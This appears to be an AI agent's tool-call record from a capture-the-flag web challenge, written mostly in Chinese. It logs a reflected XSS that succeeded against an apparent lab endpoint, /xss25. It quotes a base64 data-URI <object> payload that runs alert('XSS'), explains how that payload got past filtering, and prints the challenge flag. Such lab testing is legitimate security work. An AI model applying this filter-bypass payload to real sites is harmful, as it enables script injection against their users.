# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## XSS Flag 获取成功\n\n[id: xss_flag_success]\n主体: POST /xss25 solution参数\n动作: 发送 `\u003cobject data=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4=\"\u003e` payload\n观测: 响应体(1047B)返回 success_star.png 图标及 \"Congratulations! Here is the flag: flag{6fdb8636-6391-4863-a64a-f5d138d2ebbc}\"\n控制含义: 通过 data URI + base64 编码在独立文档上下文中执行 alert('XSS')，成功绕过服务端 Object.defineProperty setter 保护与 WAF 关键字过滤，确认反射型 XSS 漏洞存在且可利用","identifier":"xss_flag_obtained","next_movements":[{"id":"test_data_uri_xss","op":"done"},{"id":"test_svg_set_href","op":"done"}]}
```

